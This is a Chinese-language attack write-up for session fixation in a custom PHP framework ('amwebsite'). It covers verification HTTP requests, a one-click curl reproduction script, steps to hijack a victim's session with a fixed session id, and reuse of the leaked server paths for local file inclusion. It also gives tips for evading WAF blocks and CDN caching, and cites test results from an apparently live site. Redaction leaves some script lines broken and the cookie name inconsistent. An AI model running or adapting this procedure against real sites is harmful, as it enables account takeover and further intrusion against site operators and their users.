# amwebsite 自研 PHP 框架 CMS_Session_ID 会话固定（Session Fixation）

## 原理
框架把 Cookie `CMS_Session_ID` 的值未经存在性/归属校验直接喂给 `session_id`，随后 `session_start`；
且 php.ini 里 `session.use_strict_mode=OFF`。
于是客户端提交任意**合法字符集**（`[a-zA-Z0-9]` 与 `-`、`,`）的 session id 时，服务端：
- 原样采纳该 id
- 不重新生成
- 不回写 `Set-Cookie`

⇒ 攻击者可以预置一个已知固定 sid，等受害者（或登录流程/机器人）访问目标后，受害者会话即绑定该 sid，
攻击者拿同一 Cookie 直接接管会话（配合任意登录/鉴权区即为可落地的 session fixation → session hijack 原语）。

非法字符值另有信息泄露价值：值直通 `session_id` 会触发 PHP Warning，回显框架绝对路径与 session save_path。

## 前置条件
- 零凭据、无需登录
- 目标为自研 PHP 框架 amwebsite（特征路径 `/core/framework/core/base.php`，session 落盘 `/www/wwwroot/site/`）
- Cookie 名 `CMS_Session_ID`（换站先抓响应头确认真名）

## 判定三步

### 1) 基线：无 Cookie → 服务端生成
```http
GET / HTTP/2
Host: <TARGET>
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/203.0.113.143 Safari/537.36
```
期望：响应头出现 `set-cookie: PHPSESSID=XXXXXXXXXXXXXXXXXXXXXXXXXX

### 2) 自选合法 id → 无 Set-Cookie = strict_mode 关闭（核心判据）
```http
GET / HTTP/2
Host: <TARGET>
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/203.0.113.143 Safari/537.36
Cookie: PHPSESSID=XXXXXXXXXXXXXXXXXXXXXXXXXX
```
连发 5 次，全部 200（完整首页，本例 ~239434B；缓存故障态 1079B），响应头**始终无 set-cookie**。
判据：只要服务端采纳自选 id 且不重生成 ⇒ `session.use_strict_mode=OFF`，fixation 成立。

### 3) 非法字符 → 路径回显（附带信息泄露）
```http
GET / HTTP/2
Host: <TARGET>
Cookie: PHPSESSID=XXXXXXXXXXXXXXXXXXXXXXXXXX
```
期望回显：
```
<b>Warning</b>: session_start: The session id is too long or contains illegal characters ... 
 in /www/wwwroot/site/ on line 88
Failed to read session data: files (path: /www/wwwroot/site/)
```
证明 Cookie 值直通 `session_id`/`session_start`，并泄露框架绝对路径与 save_path。

## 一键复现脚本
```bash
T="<TARGET>" # 目标域名，不带 https://
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/203.0.113.143 Safari/537.36"

echo "[1] 无 Cookie 基线"
curl -sD - -o /dev/null -A "$UA" "https://$T/" | grep -i set-cookie

echo "[2] 自选合法 id x5（看是否回写 set-cookie）"
for i in 1 2 3 4 5; do
 curl -sD - -o /dev/null -A "$UA" -H "Cookie: PHPSESSID=XXXXXXXXXXXXXXXXXXXXXXXXXX
 | grep -i set-cookie || echo " #$i 无 set-cookie -> 采纳自选 id"
done

echo "[3] 非法字符 -> 路径回显"
curl -s -A "$UA" -H "Cookie: PHPSESSID=XXXXXXXXXXXXXXXXXXXXXXXXXX
 | grep -iE "session_start|base\.php|save_path|session data"
```

## 利用面
- 配合任一登录/鉴权接口：先在第 2 步确定的固定 sid 下让受害者/机器人访问 → 受害者会话即绑定该 sid → 攻击者用同一 Cookie 直接接管
- 也可对已登录站点做「先登录再回灌固定 sid」的会话保持测试
- 第 3 步泄露的绝对路径可直接喂 LFI / 任意文件读取 / php-fpm SCRIPT_FILENAME 拼接

## 失败常见原因
1. 第 2 步稳定出现指向新随机值的 set-cookie → strict_mode 实为开启，fixation 不成立（证伪条件）
2. Cookie 名不同（换框架/换站）→ 先抓响应头看实际 set-cookie 名再套
3. 非法字符值被 WAF 直接 403 → 换字符组合或去掉第 3 步（不影响 fixation 判定）
4. CDN 缓存命中 → 加间隔（≥1s）、换 UA、带 `Cache-Control: no-cache`

## 实测证据（脱敏）
- 无 Cookie：`set-cookie: PHPSESSID=XXXXXXXXXXXXXXXXXXXXXXXXXX
- 自选合法 id：5 次均 200，完整首页 239434B / 缓存故障态 1079B，**始终无 set-cookie**
- 非法字符：回显 `base.php:88` + save_path `/www/wwwroot/site/`
